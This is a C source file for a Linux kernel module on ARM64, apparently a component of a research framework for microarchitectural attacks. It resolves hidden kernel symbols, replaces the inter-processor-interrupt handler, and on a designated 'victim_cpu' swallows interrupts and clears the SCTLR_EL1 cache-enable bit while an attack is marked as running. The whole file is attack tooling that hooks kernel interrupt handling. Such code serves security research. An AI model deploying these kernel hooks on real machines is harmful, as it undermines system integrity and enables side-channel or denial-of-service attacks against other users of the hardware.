#include "pp_module.h"
#include "../ppc/pp.h"
#include <linux/kthread.h>
#include <linux/completion.h>
#include <linux/delay.h> 
#include <linux/irq.h>

struct pp_module_s* ipi_hj_ptr;
void (*arch_send_call_function_single_ipi_p)(int cpu);
static void (*original_gic_handler)(struct pt_regs *);
static irqreturn_t (*original_arch_timer_handler_phys)(int irq, void *dev_id);

static void (*handle_arch_irq_p)(struct pt_regs *);
static struct irq_desc* (*irq_to_desc_p)(unsigned int irq);
static struct irqaction *action;
typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
extern kallsyms_lookup_name_t kallsyms_lookup_name_restored;
void setup_rodata_hj(void);
void* kallsyms_lookup_auto(char* sym_name);
void memcpy_rodata(PpVirtAddr_t addr,size_t size,PpVirtAddr_t value_ptr);

#define SINGLE_FUNC_IPI_IRQ 2
PP_CACHE_ALIGNED irqreturn_t pp_ipi_handle_irq(int irq, void *dev_id){
    int curr_cpu = smp_processor_id();
    if(ipi_hj_ptr->attack_status==PP_ATTACK_WORKING){
        if(curr_cpu==ipi_hj_ptr->pp_config.victim_cpu){
                // irq and curr_cpu are matching our target
                // we do not do anything (avoid unneccesary computation)
                
                return IRQ_HANDLED; 
        }
        
    }
    return original_arch_timer_handler_phys(irq,dev_id);
}
// new gic_irq_handler
static void hj_gic_handle_irq(struct pt_regs *regs)
{
    size_t value=0;
    int curr_cpu = smp_processor_id();
    if(ipi_hj_ptr->attack_status==PP_ATTACK_WORKING){
            if(curr_cpu==ipi_hj_ptr->pp_config.victim_cpu){
                //printk(KERN_INFO "PP_KERN_MODULE: IRQ HJ on %i\n",curr_cpu);
                asm volatile("MRS %0,SCTLR_EL1" : : "r"(value));

                asm volatile("MSR SCTLR_EL1,%0" : : "r"(value&(~0x04)));
                asm volatile("DSB SY\nISB");
                //disabling cacheablity
                original_gic_handler(regs);
                //asm volatile("MSR SCTLR_EL1,%0" : : "r"(value));
                //asm volatile("DSB SY\nISB");
                return;
            }
    }
    original_gic_handler(regs);
    return;
}
void send_ipi(int cpu){
    //it is better to use the function pointer directly
    arch_send_call_function_single_ipi_p(cpu);
}
void setup_ipi_func(struct pp_module_s* ptr){
    setup_rodata_hj();
    ipi_hj_ptr=ptr;
    //search all pointers needed
    irq_to_desc_p = (void*) kallsyms_lookup_name_restored("irq_to_desc");
	arch_send_call_function_single_ipi_p = (void*) kallsyms_lookup_name_restored("arch_send_call_function_single_ipi");
  
    struct irq_desc *desc = irq_to_desc_p(SINGLE_FUNC_IPI_IRQ); 
    printk(KERN_INFO "PP_KERN_MODULE: overriding handler action for desc=%lx\n",(size_t) desc);
    handle_arch_irq_p=kallsyms_lookup_auto("handle_arch_irq");
    action = desc->action;
    original_arch_timer_handler_phys = action->handler;
    //make_rodata_writable();
    action->handler = pp_ipi_handle_irq;
    //make_rodata_readonly();

    original_gic_handler = *(unsigned long*)handle_arch_irq_p;
    //make_rodata_writable();
    unsigned long value=(unsigned long)hj_gic_handle_irq;
    //memcpy_rodata((void*)handle_arch_irq_p,sizeof(unsigned long),(void*)&value);
    //make_rodata_readonly();
}

void disable_ipi_func(void){
    if(original_arch_timer_handler_phys!=NULL){
        //make_rodata_writable();
        action->handler = original_arch_timer_handler_phys;
        //make_rodata_readonly();
        //unsigned long value=(unsigned long)original_gic_handler;
        //memcpy_rodata((void*)handle_arch_irq_p,sizeof(unsigned long),(void*)&value);
    }
}
